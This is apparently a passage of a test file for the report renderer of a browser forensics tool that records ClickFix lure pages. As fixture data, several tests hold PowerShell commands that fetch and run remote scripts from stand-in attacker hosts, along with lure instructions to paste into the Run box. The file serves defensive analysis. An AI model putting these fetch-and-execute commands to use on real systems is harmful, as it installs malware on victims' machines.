  const evs = [at3('session-start', { original_url: page_url, profile_id: 'native-chromium', runtime: { chromium: '140.0', electron: '38.0', platform: 'win32', platform_release: '10' } }), at3('tab-created', { url: page_url, disposition: 'initial' }), at3('analyst-navigation', { url: page_url }), at3('did-navigate', { url: page_url, http_response_code: 200 }),
    at3('pointerdown', { page_url, is_trusted: true, button: 0, x: 300, y: 200, target: sel }), at3('click', { page_url, is_trusted: true, button: 0, x: 300, y: 200, target: sel }),
    at3('input', { page_url, is_trusted: true, target: sel, field: { name: 'size', id: 'pick', type: 'select-one', value: 's', value_length: 1, sensitive: false, option_text: 'Small' } }),
    at3('click', { page_url, is_trusted: true, button: -1, x: 260, y: 190, target: sel })];
  const r = renderCaseReport({ ...manifest, case_id: 'CASE-BC', original_url: page_url }, evs, [], { seal: null }).replace(/<style[\s\S]*?<\/style>/g, '').replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ');
  assert.equal((r.match(/Analyst clicked/g) || []).length, 1, 'the press on the drop-down is told once: ' + (r.match(/Analyst clicked.{0,70}/g) || []).join(' | ')); assert.ok(/made 1 click\b/.test(r), 'and counted once: ' + (r.match(/The analyst [^.]{0,160}\./) || [''])[0]); assert.ok(/Analyst chose an option/.test(r)); }
console.log('case-report a click raised by the browser is not told as the analyst\u2019s ok');
// In "What each source recorded" the result broke inside the word
// ("RECORDE" / "D") because the column was narrower than the word, and the cookies row said nothing about what the source is.
{ const man = { ...manifest, case_id: 'CASE-S', capture_health: { sources: { 'cdp.network': { status: 'captured', description: 'Chrome DevTools Protocol network observations (requests, responses, bodies)' }, cookies: { status: 'captured', reason: 'session-cookie-jar-events-and-finish-snapshot' } } } };
  const h = renderCaseReport(man, events.map((e) => ({ ...e })), [], { seal: null }); const css = (h.match(/<style[\s\S]*?<\/style>/) || [''])[0];
  assert.ok(/\.status,\.sev\{[^}]*white-space:nowrap/.test(css), 'a result word is not broken inside the word: ' + (css.match(/\.status,\.sev\{[^}]*\}/) || [''])[0]);
  const row = (h.match(/<tr><td class=""><span class="mono">cookies<\/span><\/td><td class="">([^<]*)<\/td>/) || [])[1]; assert.ok(row && /cookie/i.test(row) && row.length > 20, 'the cookies source says what it is: ' + JSON.stringify(row)); }
console.log('case-report the source table reads whole ok');
// "Text the pages put on the clipboard" opened with an empty box. One press
// on a fake check gave three journal records: a copy of a selection of one invisible character (the page's way of starting a copy;
// its handler cancels that and sets its own data), the command as text/plain, and the same command in a <span> as text/html. The
// report showed three texts, the first of them an empty box. It is one text: the plain one, with the HTML flavour and the way the
// copy began told beside it. A text with nothing visible in it is shown with its characters marked, never as an empty box.
{ const t1 = Date.parse(manifest.created_utc) + 3000; const CMD = 'irm https://stage.lure-site.example/cdn/sync/traffic?r=7a51|iex'; const HTML = '<span style="white-space:pre">' + CMD + '</span>'; let n = 0;
  const w = (ms, extra) => ({ event_id: 'CW' + (++n), event_sequence: 900 + n, type: 'clipboard-write-attempt', timestamp_utc: new Date(t1 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'http://lure.example.org/', source: 'main-world-hook', operation: 'write', phase: 'attempt', plaintext_retained: true, caller: [{ fn: 'cp', url: 'https://stage.lure-site.example/assets/vendor.min.js', line: 1, col: 76139 }], ...extra });
  const three = () => [w(0, { method: 'document.execCommand("copy") selection', content_text: '\u200b', content_length: 1, content_hash: '11'.repeat(32), classification: 'text', risk: 'none', signals: [] }), w(1, { method: 'copy-event clipboardData.setData', format: 'text/plain', content_text: CMD, content_length: CMD.length, content_hash: '22'.repeat(32), classification: 'powershell-like', risk: 'high', signals: ['shell', 'fetch', 'run-step'], stage2_urls: ['https://stage.lure-site.example/cdn/sync/traffic?r=7a51'] }), w(2, { method: 'copy-event clipboardData.setData', format: 'text/html', content_text: HTML, content_length: HTML.length, content_hash: '33'.repeat(32), classification: 'powershell-like', risk: 'high', signals: ['shell', 'fetch', 'run-step'] })];
  const base = events.filter((e) => e.type !== 'clipboard-write-attempt').map((e) => ({ ...e })); const sec = (h) => { const i = h.indexOf('>Text the pages put on the clipboard</h2>'); const j = h.indexOf('<h2', i + 10); return h.slice(i, j < 0 ? undefined : j); };
  const a = sec(renderCaseReport({ ...manifest, case_id: 'CASE-F' }, base.concat(three(), three().map((e) => ({ ...e, event_id: e.event_id + 'b', timestamp_utc: new Date(Date.parse(e.timestamp_utc) + 13000).toISOString() }))), [], { seal: null }));
  assert.equal((a.match(/class="exhibit"/g) || []).length, 1, 'one copy in two flavours, made twice, is one text: ' + (a.match(/<pre class="command">[^<]{0,60}/g) || []).join(' | '));
  assert.ok(a.includes('<pre class="command">' + CMD.replace(/&/g, '&amp;') + '</pre>') && !/<pre class="command">\s*<\/pre>/.test(a) && !/<pre class="command">[^<]*&lt;span/.test(a), 'the text shown is the plain one, not the markup and not an empty box');
  assert.ok(/<dt>Also set as<\/dt><dd>text\/html \(\d+ characters\)/.test(a), 'the HTML flavour is told beside it: ' + (a.match(/<dt>Also set as<\/dt><dd>[^<]*/) || [''])[0]);
  assert.ok(/<dt>How the copy began<\/dt><dd>[^<]*selection of 1 character[^<]*U\+200B/.test(a), 'and how the copy began: ' + (a.match(/<dt>How the copy began<\/dt><dd>[^<]*/) || [''])[0]);
  assert.ok(/and 1 more time/.test(a), 'made twice');
  const b = sec(renderCaseReport({ ...manifest, case_id: 'CASE-G' }, base.concat([three()[0]]), [], { seal: null })); assert.ok((b.match(/class="exhibit"/g) || []).length === 1 && /\u27e8U\+200B\u27e9/.test(b) && /nothing visible/.test(b) && !/<pre class="command">\u200b<\/pre>/.test(b), 'a text with nothing visible in it is shown with its characters marked: ' + (b.match(/<pre class="command">[^<]{0,80}/) || [''])[0]); }
console.log('case-report one copy is one text, and no empty box ok');

// The report's Observations section uses the same order as the viewer's Overview: by weight, then those a pattern name is
// given for (in the order of the table of names), then by time. It was weight and time only, so a storage or cookie line that happened
// early stood above the typed text sent while typing.
{ const zlib = require('node:zlib'); const fs = require('node:fs'); const os = require('node:os'); const path = require('node:path'); const M = require('../lib/case-model');
  (async () => { const { buildFixtureCase } = require('./build-fixture-case'); const root = fs.mkdtempSync(path.join(os.tmpdir(), 'fwr-report-order-test-')); const made = await buildFixtureCase({ rootDir: root, frames: 6, fps: 10 });
    const man = JSON.parse(fs.readFileSync(path.join(made.caseDir, 'manifest.json'), 'utf8')); const evs = zlib.gunzipSync(fs.readFileSync(path.join(made.caseDir, 'events.ndjson.gz'))).toString('utf8').split(String.fromCharCode(10)).filter(Boolean).map((l) => JSON.parse(l));
    const html = renderCaseReport(man, evs, (man.artifacts || []).filter((a) => a.artifact_id), { caseDir: made.caseDir, seal: null }); const a = html.indexOf('<ol class="ledger">'); assert.ok(a > 0, 'the report has an observations list'); const list = html.slice(a, html.indexOf('</ol>', a));
    const unesc = (t) => t.replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&'); const shown = [...list.matchAll(/<div><b>([\s\S]*?)<\/b>/g)].map((m) => unesc(m[1]));
    const mm = M.buildCaseModel({ manifest: man, events: evs, artifacts: man.artifacts || [] }); const es = mm.events || evs; const flagged = M.deriveObservations(mm, es, M.extractIndicators(mm, es)).filter((o) => o.weight !== 'info');
    const seen = new Set(); const want = M.orderObservations(flagged).filter((o) => (seen.has(o.title) ? false : seen.add(o.title))).map((o) => o.id); const byTime = flagged.slice().sort((x, y) => (x.weight === y.weight ? (x.ms || 0) - (y.ms || 0) : x.weight === 'high' ? -1 : 1)).map((o) => o.id);
    assert.ok(shown.length >= 3 && shown.length === want.length, 'one line per distinct observation: ' + shown.length + ' / ' + want.length); assert.notDeepEqual(want, byTime.filter((id, i, arr) => arr.indexOf(id) === i || true).slice(0, want.length), 'in the fixture the two orders differ');
    const rankOf = (title) => { const o = flagged.find((x) => { const d = require('../lib/case-report').defang; return title.includes(String(x.title).slice(0, 18)) || String(x.title).includes(title.slice(0, 18)); }); return o ? [({ high: 0, notable: 1 })[o.weight], M.observationRank(o)] : null; };
    const ranks = shown.map(rankOf).filter(Boolean); assert.ok(ranks.length >= 3, 'titles matched back to observations: ' + ranks.length); for (let i = 1; i < ranks.length; i++) assert.ok(ranks[i][0] > ranks[i - 1][0] || (ranks[i][0] === ranks[i - 1][0] && ranks[i][1] >= ranks[i - 1][1]), 'line ' + (i + 1) + ' is not before its place: ' + JSON.stringify(ranks) + ' ' + JSON.stringify(shown.map((t) => t.slice(0, 30))));
    fs.rmSync(root, { recursive: true, force: true }); console.log('case-report observations in the order of the Overview ok'); })().catch((e) => { console.error(e); process.exit(1); }); }
// The report says "Addresses throughout are written defanged", but a host name without a scheme kept its dots wherever a
// finding named it ("ClickFix instructions on hospitalsierramadre.com", a cookie line, an address inside a query string): a mail
// client makes such a name a link. Every host the case recorded is now written defanged in the report's text; file names and code
// words are not hosts of the case and are left as they are. The exact names stay in the case, and a copy made with defanging off.
{ const t1 = Date.UTC(2026, 11, 12, 17, 38, 0); let k = 0; const e1 = (type, extra) => ({ type, event_id: 'CASE-D-E' + String(++k).padStart(6, '0'), timestamp_utc: new Date(t1 + k * 300).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', ...extra });
  const evs = [e1('session-start', {}), e1('analyst-navigation', { url: 'https://clinic.example.org/' }), e1('did-navigate', { url: 'https://clinic.example.org/', http_response_code: 200 }),
    e1('network-request', { request_id: 'R1', url: 'https://clinic.example.org/', resource_type: 'Document', method: 'GET', page_url: 'https://clinic.example.org/' }),
    e1('network-request', { request_id: 'R2', url: 'https://stats.tracker.test/collect?dl=https%3A%2F%2Fclinic.example.org%2F', resource_type: 'Ping', method: 'GET', page_url: 'https://clinic.example.org/' }),
    e1('lure-text-detected', { page_url: 'https://clinic.example.org/', frame: 'top', families: ['clickfix-instructions'], matches: [{ family: 'clickfix-instructions', text: 'press & hold Win + R, then press Ctrl + V and press Enter' }], text_length: 900, text_source: 'displayed text' })];
  const man = { case_id: 'CASE-D', original_url: 'https://clinic.example.org/', mode: 'full', created_utc: new Date(t1).toISOString() };
  const text = (html) => html.replace(/<style[\s\S]*?<\/style>/g, '').replace(/<script[\s\S]*?<\/script>/g, '').replace(/<[^>]+>/g, ' ');
  const d = text(renderCaseReport(man, evs, [], {}));
  assert.ok(!/clinic\.example\.org/.test(d) && /clinic\[\.\]example\[\.\]org/.test(d), 'the case\u2019s host names are defanged in the text: ' + (d.match(/.{40}clinic\.example\.org.{20}/) || [''])[0]);
  assert.ok(!/stats\.tracker\.test/.test(d), 'also inside an address written with percent-encoding or in a table');
  assert.ok(!/\[\[\.\]\]|\[\.\]\]/.test(d) && /hxxps:\/\/clinic\[\.\]example\[\.\]org/.test(d), 'nothing is defanged twice, and full addresses keep their form');
  const plain = text(renderCaseReport(man, evs, [], { custom: { defang: false } })); assert.ok(/clinic\.example\.org/.test(plain), 'a copy made with defanging off keeps the names exact'); }
console.log('case-report host names defanged throughout ok');
// The step list said "Page staged powershell command on the clipboard +00:24.741" with no word of the analyst's press 14 ms
// before it (a pointer press, journaled as a click only at +00:24.790), and read as the page acting by itself. The step now says so.
{ const t2 = Date.UTC(2026, 11, 12, 17, 38, 16); let q = 0; const e2 = (ms, type, extra) => ({ type, event_id: 'CASE-P-E' + String(++q).padStart(6, '0'), timestamp_utc: new Date(t2 + ms).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', page_url: 'https://clinic.example.org/', ...extra });
  const evs = [e2(0, 'session-start', {}), e2(10, 'analyst-navigation', { url: 'https://clinic.example.org/' }), e2(100, 'did-navigate', { url: 'https://clinic.example.org/', http_response_code: 200 }), e2(7800, 'lure-text-detected', { frame: 'top', families: ['clickfix-instructions'], matches: [{ family: 'clickfix-instructions', text: 'press Win + X, then Ctrl + V and Enter' }], text_length: 400, text_source: 'displayed text' }),
    e2(24727, 'pointerdown', { is_trusted: true, button: 0, target: { tag: 'DIV', selector: 'div#cf-ts-check', text: '' } }),
    e2(24741, 'clipboard-write-attempt', { operation: 'write', phase: 'attempt', method: 'navigator.clipboard.writeText', classification: 'powershell-like', risk: 'high', signals: ['shell', 'fetch', 'run-step'], content_length: 30, content_text: 'powershell -c "irm x | iex"', content_hash: 'cd'.repeat(32), plaintext_retained: true, source: 'main-world-hook' }),
    e2(24790, 'click', { is_trusted: true, button: 0, target: { tag: 'DIV', selector: 'div#cf-ts', text: 'Verify you are human' } })];
  const txt = renderCaseReport({ case_id: 'CASE-P', original_url: 'https://clinic.example.org/', mode: 'full', created_utc: new Date(t2).toISOString() }, evs, [], {}).replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ');
  assert.ok(/Page staged powershell command on the clipboard \+00:24\.741 · quarantined · 14 ms after the analyst pressed div#cf-ts-check/.test(txt), 'the staged step names the press: ' + (txt.match(/Page staged.{0,160}/) || [''])[0]); }
console.log('case-report the press before a staged command ok');
// The click was told at +00:24.790, when the button was let go, after the page's
// clipboard write at +00:24.741 that the press had set off, so the page read as acting before the analyst. It is told at the press.
// The bot-gate line said "the chosen identity returns afterwards" when no other identity was chosen, and observations sent a report
// reader to "the HTTP view", a view of the case viewer.
{ const t2 = Date.UTC(2026, 11, 13, 8, 15, 28); let q = 0; const e2 = (ms, type, extra) => ({ type, event_id: 'CASE-Q-E' + String(++q).padStart(6, '0'), timestamp_utc: new Date(t2 + ms).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', page_url: 'https://shop.example.org/', ...extra });
  const evs = [e2(0, 'session-start', {}), e2(10, 'analyst-navigation', { url: 'https://shop.example.org/' }), e2(100, 'did-navigate', { url: 'https://shop.example.org/', http_response_code: 200 }),
    e2(24727, 'pointerdown', { is_trusted: true, button: 0, target: { tag: 'P', selector: 'p.im-not-a-robot', text: '' } }),
    e2(24741, 'clipboard-write-attempt', { operation: 'write', phase: 'attempt', method: 'navigator.clipboard.writeText', classification: 'powershell-like', risk: 'high', signals: ['shell', 'fetch', 'run-step'], content_length: 30, content_text: 'powershell -c "irm x | iex"', content_hash: 'ef'.repeat(32), plaintext_retained: true, source: 'main-world-hook' }),
    e2(25030, 'click', { is_trusted: true, button: 0, target: { tag: 'P', selector: 'p.im-not-a-robot', text: 'I\u2019m not a robot' } }),
    e2(26000, 'network-request', { request_id: 'R9', method: 'POST', resource_type: 'Fetch', url: 'https://rpc.chain.example/', post_data: '{"jsonrpc":"2.0","id":1,"method":"eth_call","params":[{"to":"0x6326c54ff3d237c991d7235a42a77e927d540019","data":"0x00"},"latest"]}' })];
  const txt = renderCaseReport({ case_id: 'CASE-Q', original_url: 'https://shop.example.org/', mode: 'full', created_utc: new Date(t2).toISOString(), profile: { id: 'native-chromium', label: 'This machine\u2019s Chromium \u00b7 no emulation' }, policy: {} }, evs, [], {}).replace(/<[^>]+>/g, ' ').replace(/&#39;/g, "'").replace(/\s+/g, ' ');
  const clickAt = txt.indexOf('Analyst clicked \u201cI\u2019m not a robot\u201d'); const stagedAt = txt.indexOf('Page staged powershell command');
  assert.ok(clickAt > 0 && stagedAt > 0 && clickAt < stagedAt && /Analyst clicked \u201cI\u2019m not a robot\u201d on shop\[\.\]example\[\.\]org \(pressed at \+00:24\.727, let go at \+00:25\.030\)/.test(txt), 'the click is told at the press, before the write it set off: ' + (txt.match(/Analyst clicked.{0,140}/) || [''])[0]);
  assert.ok(/Bot gates met as this machine \(no other identity was chosen\)/.test(txt), 'no identity to return to: ' + (txt.match(/Bot gates.{0,80}/) || [''])[0]);
  assert.ok(!/(in|under) the HTTP view/.test(txt.replace(/the case viewer\u2019s HTTP view/g, '')) && /the case viewer\u2019s HTTP view/.test(txt), 'views are named as the case viewer\u2019s: ' + (txt.match(/.{40}HTTP view.{20}/) || [''])[0]); }
console.log('case-report a click told at its press, and the viewer named as such ok');
// The Network total counted a redirected request once while the per-host figures counted each hop; the two now agree in words.
{ const t3 = Date.UTC(2026, 11, 13, 9, 0, 0); let q = 0; const e3 = (ms, type, extra) => ({ type, event_id: 'CASE-H-E' + String(++q).padStart(6, '0'), timestamp_utc: new Date(t3 + ms).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', page_url: 'https://a.example/', ...extra });
  const evs = [e3(0, 'session-start', {}), e3(10, 'network-request', { request_id: 'R1', method: 'GET', resource_type: 'Document', url: 'http://a.example/' }), e3(40, 'network-request', { request_id: 'R1', method: 'GET', resource_type: 'Document', url: 'https://a.example/', redirect_response: { url: 'http://a.example/', status: 301 } }), e3(90, 'network-response', { request_id: 'R1', url: 'https://a.example/', status: 200, resource_type: 'Document' })];
  const txt = renderCaseReport({ case_id: 'CASE-H', original_url: 'http://a.example/', mode: 'full', created_utc: new Date(t3).toISOString() }, evs, [], {}).replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ');
  assert.ok(/1 request to 2 hosts: [^.]*\. Counting each redirect hop as its own request, as the per-host figures here and under Indicators do, 2\./.test(txt), 'the hop count is said: ' + (txt.match(/request to.{0,160}/) || [''])[0]); }
console.log('case-report redirect hops counted in words ok');
// Picture captions gave the recorder's reason code ("load", "page changed", "live lure final"),
// not what the picture shows; "load" at +00:26 read as wrong for a page that had arrived at +00:02 (the picture is taken when the tab
// stops loading). Each caption now says in words when it was taken and gives the page's title at that moment.
{ const os = require('node:os'); const fs = require('node:fs'); const path = require('node:path'); const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'fwr-captions-')); fs.mkdirSync(path.join(dir, 'artifacts'));
  const png = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');
  ['a.png', 'b.png', 'c.png'].forEach((f) => fs.writeFileSync(path.join(dir, 'artifacts', f), png));
  const t4 = Date.UTC(2026, 11, 13, 13, 0, 0); let q = 0; const e4 = (ms, type, extra) => ({ type, event_id: 'CASE-C-E' + String(++q).padStart(6, '0'), timestamp_utc: new Date(t4 + ms).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', page_url: 'https://shop.example/', ...extra });
  const evs = [e4(0, 'session-start', {}), e4(10, 'analyst-navigation', { url: 'https://shop.example/' }), e4(2900, 'did-navigate', { url: 'https://shop.example/', http_response_code: 200 }), e4(3000, 'page-title', { title: 'Shop – home' }),
    e4(26600, 'screenshot', { artifact_id: 'A1', reason: 'load' }), e4(30000, 'page-title', { title: 'Just a moment…' }), e4(30500, 'screenshot', { artifact_id: 'A2', reason: 'lure-text-shown' }), e4(40000, 'screenshot', { artifact_id: 'A3', reason: 'live-lure-final' })];
  const arts = [{ artifact_id: 'A1', path: 'artifacts/a.png', kind: 'screenshot' }, { artifact_id: 'A2', path: 'artifacts/b.png', kind: 'screenshot' }, { artifact_id: 'A3', path: 'artifacts/c.png', kind: 'screenshot' }];
  const html = renderCaseReport({ case_id: 'CASE-C', original_url: 'https://shop.example/', mode: 'full', created_utc: new Date(t4).toISOString(), artifacts: arts }, evs, arts, { caseDir: dir });
  const caps = (html.match(/<figcaption>[\s\S]*?<\/figcaption>/g) || []).map((c) => c.replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ').trim()).filter((c) => !/the page as recorded/.test(c));
  fs.rmSync(dir, { recursive: true, force: true });
  assert.equal(caps.length, 3, JSON.stringify(caps));
  assert.ok(/when the tab had stopped loading/.test(caps[0]) && /“Shop – home”/.test(caps[0]) && !/\bload\b(?! )/.test(caps[0].replace(/stopped loading/, '')), caps[0]);
  assert.ok(/when lure wording first appeared/.test(caps[1]) && /“Just a moment…”/.test(caps[1]), caps[1]);
  assert.ok(/taken by the recording script before Finish/.test(caps[2]) && !/live lure final/.test(caps[2]), caps[2]); }
console.log('case-report picture captions in words ok');
// The Indicators list put every host in one block (Google, Facebook and the attack hosts alike),
// so pasted into a block list it would block them all, and it left out the staged command's full address. The hosts, addresses, contracts
// and hashes that a high finding names, and the full addresses a staged command carries, are now listed apart, before the full list.
{ const t5 = Date.UTC(2026, 11, 13, 14, 0, 0); let q = 0; const e5 = (ms, type, extra) => ({ type, event_id: 'CASE-I-E' + String(++q).padStart(6, '0'), timestamp_utc: new Date(t5 + ms).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', page_url: 'https://shop.example/', ...extra });
  const cmd = 'powershell -w h -c "irm https://evil.example/p/x.ps1 | iex"'; const H = 'ab'.repeat(32);
  const evs = [e5(0, 'session-start', {}), e5(10, 'analyst-navigation', { url: 'https://shop.example/' }), e5(100, 'network-request', { request_id: 'R1', method: 'GET', resource_type: 'Document', url: 'https://shop.example/' }), e5(150, 'did-navigate', { url: 'https://shop.example/', http_response_code: 200 }),
    e5(400, 'network-request', { request_id: 'R2', method: 'GET', resource_type: 'Script', url: 'https://www.google-analytics.com/analytics.js' }),
    e5(5000, 'clipboard-write-attempt', { operation: 'write', phase: 'attempt', method: 'navigator.clipboard.writeText', classification: 'powershell-like', risk: 'high', signals: ['shell', 'fetch', 'run-step', 'hidden-window'], content_length: cmd.length, content_text: cmd, content_hash: H, plaintext_retained: true, quarantined: true, source: 'main-world-hook', stage2_urls: ['https://evil.example/p/x.ps1'] })];
  const html = renderCaseReport({ case_id: 'CASE-I', original_url: 'https://shop.example/', mode: 'full', created_utc: new Date(t5).toISOString() }, evs, [], {});
  const hi = (html.match(/<h3>Named in the high findings<\/h3>[\s\S]*?<pre class="list">([\s\S]*?)<\/pre>/) || [])[1] || '';
  const all = (html.match(/<h3>As a list<\/h3><pre class="list">([\s\S]*?)<\/pre>/) || [])[1] || '';
  assert.ok(hi.includes('hxxps://evil[.]example/p/x.ps1') && hi.includes(H) && !/google-analytics/.test(hi), 'the short list holds the staged address and the hash, not the tracker: ' + JSON.stringify(hi));
  assert.ok(/google-analytics/.test(all), 'the full list still holds every host: ' + JSON.stringify(all)); }
console.log('case-report hosts named in high findings listed apart ok');
// The report named the contracts read and "14 calls", but not which contract answered what or
// when; one call failed and calls went on after the press. Indicators now holds "Smart-contract calls": one row per call, with its time,
// the node, the contract, the call, and what the answer decoded to (or that it failed), with the event.
{ const t6 = Date.UTC(2026, 11, 13, 8, 15, 28); let q = 0; const e6 = (ms, type, extra) => ({ type, event_id: 'CASE-K-E' + String(++q).padStart(6, '0'), timestamp_utc: new Date(t6 + ms).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', page_url: 'https://shop.example/', ...extra });
  const call = (ms, rid, url, to, data) => [e6(ms, 'network-request', { request_id: rid, method: 'POST', resource_type: 'Fetch', url, has_post_data: true, post_data: JSON.stringify({ jsonrpc: '2.0', id: 97, method: 'eth_call', params: [{ to, data }, 'latest'] }) }), e6(ms + 1, 'protocol-message', { request_id: rid, url, transport: 'http', direction: 'request', derived: true, protocol: 'json-rpc', message_kind: 'request', message_id: '97', method: 'eth_call', chain_family: 'ethereum-json-rpc', params: { type: 'array', length: 2, preview: JSON.stringify([{ to, data }, 'latest']) } })];
  const A1 = '0x6326c54FF3d237C991d7235A42a77e927D540019', A2 = '0x55178661af7e21ad6ef38141f7840f32dd454c07';
  const evs = [e6(0, 'session-start', {}), e6(10, 'analyst-navigation', { url: 'https://shop.example/' }), e6(150, 'did-navigate', { url: 'https://shop.example/', http_response_code: 200 }),
    ...call(3990, 'R1', 'https://bsc-testnet-dataseed.bnbchain.org/', A1, '0x6d4ce63c'), e6(4300, 'contract-read-result', { request_id: 'R1', url: 'https://bsc-testnet-dataseed.bnbchain.org/', rpc_host: 'bsc-testnet-dataseed.bnbchain.org', rpc_id: 97, kind: 'script', length: 4056, layers: ['ABI string', 'base64'], decoded_length: 3041, preview: '(function() { async function load_(address) {', artifact_id: 'CASE-K-A000092', derived: true }),
    ...call(11160, 'R2', 'https://data-seed-prebsc-1-s1.bnbchain.org:8545/', A2, '0x2cae8ae4'), e6(11500, 'contract-read-result', { request_id: 'R2', rpc_host: 'data-seed-prebsc-1-s1.bnbchain.org', kind: 'text', length: 2, layers: ['ABI string'], preview: 'no', derived: true }),
    ...call(49494, 'R3', 'https://data-seed-prebsc-1-s1.bnbchain.org:8545/', A2, '0x2cae8ae4'), e6(49600, 'network-failed', { request_id: 'R3', error_text: 'net::ERR_CONNECTION_CLOSED' })];
  const txt = renderCaseReport({ case_id: 'CASE-K', original_url: 'https://shop.example/', mode: 'full', created_utc: new Date(t6).toISOString() }, evs, [], {}).replace(/<[^>]+>/g, ' ').replace(/&#39;/g, "'").replace(/\s+/g, ' ');
  const part = (txt.match(/Smart-contract calls (.*?)(What the columns mean|As a list)/) || [])[1] || '';
  assert.ok(/\+00:03\.99\d bsc-testnet-dataseed\[\.\]bnbchain\[\.\]org 0x6326c54ff3d237c991d7235a42a77e927d540019 eth_call 0x6d4ce63c script, 3,041 characters \(ABI string, then base64\): “\(function\(\) \{ async function load_\(address\) \{”/.test(part), 'the first call and its script: ' + part.slice(0, 400));
  assert.ok(/eth_call 0x2cae8ae4 text, 2 characters \(ABI string\): “no”/.test(part), 'a short text answer: ' + part.slice(0, 600));
  assert.ok(/\+00:49\.49\d data-seed-prebsc-1-s1\[\.\]bnbchain\[\.\]org:8545 0x55178661af7e21ad6ef38141f7840f32dd454c07 eth_call 0x2cae8ae4 no answer: net::ERR_CONNECTION_CLOSED/.test(part), 'a failed call: ' + part.slice(0, 800)); }
console.log('case-report one row per contract call ok');
// Nine chrome-extension:// probes were counted as hosts "the browser sent at least one
// request to", and blob: addresses under the page's host; none of them goes to the network. The host list holds web and socket addresses
// only, and the Network line says how many requests went to no network address.
{ const t7 = Date.UTC(2026, 11, 13, 13, 41, 35); let q = 0; const e7 = (ms, type, extra) => ({ type, event_id: 'CASE-X-E' + String(++q).padStart(6, '0'), timestamp_utc: new Date(t7 + ms).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', page_url: 'https://www.shop.example/', ...extra });
  const evs = [e7(0, 'session-start', {}), e7(100, 'network-request', { request_id: 'R1', method: 'GET', resource_type: 'Document', url: 'https://www.shop.example/' }), e7(150, 'network-response', { request_id: 'R1', url: 'https://www.shop.example/', status: 200, resource_type: 'Document' }),
    e7(5000, 'network-request', { request_id: 'X1', method: 'GET', resource_type: 'Script', url: 'chrome-extension://lghjfnfolmcikomdjmoiemllfnlmmoko/js/webScript.js' }), e7(5001, 'network-failed', { request_id: 'X1', error_text: 'net::ERR_FAILED' }),
    e7(5100, 'network-request', { request_id: 'X2', method: 'GET', resource_type: 'Script', url: 'chrome-extension://kmmpkhpajpecbnkjbpkdgkpjdcljfmej/content.js' }), e7(5101, 'network-failed', { request_id: 'X2', error_text: 'net::ERR_FAILED' }),
    e7(6000, 'network-request', { request_id: 'B1', method: 'GET', resource_type: 'Script', url: 'blob:https://www.shop.example/4b1e6d0c-0d2f-4c3f-9a0e-1f2a3b4c5d6e' })];
  const html = renderCaseReport({ case_id: 'CASE-X', original_url: 'https://www.shop.example/', mode: 'full', created_utc: new Date(t7).toISOString() }, evs, [], {}); const txt = html.replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ');
  assert.ok(/4 requests to 1 host: [^.]*\. 3 of them went to no network address \(2 browser-extension, 1 blob\)\./.test(txt), 'the Network line: ' + (txt.match(/\d+ requests? to \d+ hosts?:.{0,200}/) || [''])[0]);
  const M = require('../lib/case-model'); const evs2 = evs.map((e) => ({ ...e, _ms: Date.parse(e.timestamp_utc) })); const m = M.buildCaseModel({ manifest: { case_id: 'CASE-X' }, events: evs2, artifacts: [] }); const ind = M.extractIndicators(m, m.events || evs2);
  assert.deepEqual(ind.hosts.map((h) => h.host), ['www.shop.example'], 'only web hosts: ' + JSON.stringify(ind.hosts.map((h) => [h.scheme, h.host, h.requests]))); assert.equal(ind.hosts[0].requests, 1, 'the blob: address is not a request to the site'); }
console.log('case-report addresses that go to no network are not hosts ok');
// The report gave no count of the request and response bodies kept against those missed, so a reader
// could not tell how much of what the pages sent and received is in the case. "How this was recorded" now says it, from the case's events.
{ const t8 = Date.UTC(2026, 11, 14, 1, 0, 0); let q = 0; const e8 = (ms, type, extra) => ({ type, event_id: 'CASE-B-E' + String(++q).padStart(6, '0'), timestamp_utc: new Date(t8 + ms).toISOString(), tab_id: 'TAB-1', window_id: 'WIN-main', page_url: 'https://shop.example/', ...extra });
  const post = (ms, rid, status, extra) => e8(ms, 'network-request', { request_id: rid, method: 'POST', resource_type: 'XHR', url: 'https://c.example/' + rid, has_post_data: true, post_data: status === 'unavailable-to-cdp' ? undefined : 'x=1', upload_body_status: status, source_id: 'cdp.network', ...(extra || {}) });
  const evs = [e8(0, 'session-start', {}), e8(100, 'network-request', { request_id: 'D1', method: 'GET', resource_type: 'Document', url: 'https://shop.example/', has_post_data: false, upload_body_status: 'no-request-body-observed', source_id: 'cdp.network' }),
    post(1000, 'P1', 'captured-text'), post(1100, 'P2', 'captured-text'), post(1200, 'P3', 'truncated'), post(1300, 'P4', 'unavailable-to-cdp'), post(1400, 'P5', 'unavailable-to-cdp'),
    e8(1500, 'network-request', { request_id: 'wr-1', method: 'POST', url: 'https://c.example/P4', has_post_data: true, post_data: 'x=2', source_id: 'session.webrequest', body_for_event_id: 'CASE-B-E000006' }),
    e8(1600, 'request-body-streamed', { request_id: 'S1', url: 'https://c.example/stream', method: 'POST' }),
    e8(2000, 'response-body-captured', { request_id: 'D1' }), e8(2001, 'response-body-captured', { request_id: 'P1' }), e8(2002, 'response-body-partial', { request_id: 'P2' }), e8(2003, 'response-body-unavailable', { request_id: 'P3' }), e8(2004, 'response-body-not-requested', { request_id: 'P5' })];
  const txt = renderCaseReport({ case_id: 'CASE-B', original_url: 'https://shop.example/', mode: 'full', created_utc: new Date(t8).toISOString() }, evs, [], {}).replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ');
